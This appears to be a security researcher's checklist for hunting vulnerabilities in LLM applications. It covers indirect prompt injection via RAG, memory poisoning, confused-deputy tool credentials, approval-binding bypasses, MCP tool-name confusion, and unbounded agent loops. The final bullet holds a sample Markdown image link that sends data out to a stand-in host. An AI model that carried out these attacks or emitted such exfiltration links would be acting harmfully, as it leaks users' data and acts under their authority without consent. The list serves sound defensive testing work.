# LLM, RAG, Memory, Tool Dispatch & MCP Boundary Hunting

- **Indirect Injection via RAG / Ingestion:** Trace untrusted writers (emails, issues, docs, web scrapes, tool outputs) → retrieval query (verify tenant/ACL predicate in the DB/vector query itself, not post-filter!) → privileged session capability.
- **Persistent Memory Poisoning:** Low-trust turn summaries written into durable cross-session/shared memory that later steer privileged sessions or tool selection.
- **Confused-Deputy Tool Authority:** Agent uses a shared service credential while tool handlers trust model-supplied `userId`/`orgId` arguments instead of binding the authenticated caller's session and re-checking resource ownership.
- **Action-Confirmation & Approval Binding:** User approves one previewed action, but retry/resume or schema coercion executes different arguments, targets, or amounts; or untrusted retrieved text triggers a side effect under the victim's valid authority without intentional user approval.
- **MCP Identity & Metadata Confusion:** Treating peer-supplied MCP tool descriptions/schemas as authorization policy; routing tool calls by unpinned/colliding tool names across multiple MCP servers; passing full ambient credentials to delegated sub-agents.
- **Output Rendering & Unbounded Loops:** Rendering model Markdown/HTML with auto-loaded external images (`![exfil](https://untrusted.example.com/?q=demo)`) or raw DOM sinks; unbounded agent tool loops exhausting paid API quotas.
